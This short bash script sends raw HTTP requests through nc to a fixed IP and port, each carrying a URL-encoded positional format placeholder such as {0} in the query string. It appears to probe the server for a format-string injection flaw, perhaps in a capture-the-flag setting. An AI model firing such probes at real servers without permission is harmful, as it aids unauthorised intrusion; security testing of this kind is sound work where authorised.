#!/bin/bash
echo "Testing positional format arguments:"
for i in 0 1 2 3; do
    echo -n "Testing {$i}: "
    printf "GET /?%%7B${i}%%7D=test HTTP/1.0\r\nHost: x\r\n\r\n" | timeout 15 nc 45.56.66.96 7789 2>/dev/null | head -1
    sleep 2
done
